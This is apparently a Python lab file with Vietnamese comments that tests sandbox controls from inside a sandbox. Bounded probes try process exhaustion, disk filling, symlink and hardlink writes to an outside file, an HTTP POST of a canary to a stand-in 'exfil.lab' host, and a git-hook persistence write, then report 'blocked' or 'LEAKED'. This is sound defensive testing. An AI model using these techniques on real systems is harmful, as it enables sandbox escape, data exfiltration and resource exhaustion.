"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import sys
import tempfile
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError:                                      # EAGAIN: Resource temporarily unavailable
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        tmp = None
        try:
            fd, tmp = tempfile.mkstemp(dir=d)      # tên duy nhất, không đụng file có sẵn
            try:
                os.write(fd, b"x")
            finally:
                os.close(fd)
            os.remove(tmp)
            tmp = None
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            if tmp:
                try:
                    os.remove(tmp)
                except OSError:
                    pass
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError:
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError:
        return "blocked"


GIT_HOOK_MARKER = "d24_probe_marker"
GIT_HOOK_CONTENT = b"d24 probe marker - safe to delete\n"


def git_hook_probe(hooks_dir: str | None = None) -> str:
    """Kỳ vọng: .git/hooks không ghi được từ trong sandbox (chống persistence qua git hook).

    Chỉ tạo file đánh dấu KHÔNG thực thi (0o644), không bao giờ ghi đè file có sẵn (O_EXCL), và dọn lại.
    "blocked" chỉ khi errno là EROFS/EACCES/EPERM; lỗi khác (ENOENT, EEXIST...) là "error:", không phải blocked.
    """
    hooks_dir = hooks_dir or os.environ.get("D24_GIT_HOOKS", os.path.abspath(".git/hooks"))
    path = os.path.join(hooks_dir, GIT_HOOK_MARKER)
    created = False
    try:
        fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o644)
        created = True
        try:
            os.write(fd, GIT_HOOK_CONTENT)
        finally:
            os.close(fd)
        result, name, msg = "LEAKED", "-", "-"
    except OSError as e:
        name = errno.errorcode.get(e.errno, str(e.errno))
        msg = e.strerror or "-"
        if e.errno in (errno.EROFS, errno.EACCES, errno.EPERM):
            result = "blocked"
        else:
            result = f"error: {name} {msg}"
    finally:
        if created and os.path.lexists(path):
            os.remove(path)
    print(f"git_hook_probe: {result} {name} {msg}", file=sys.stderr)
    return result
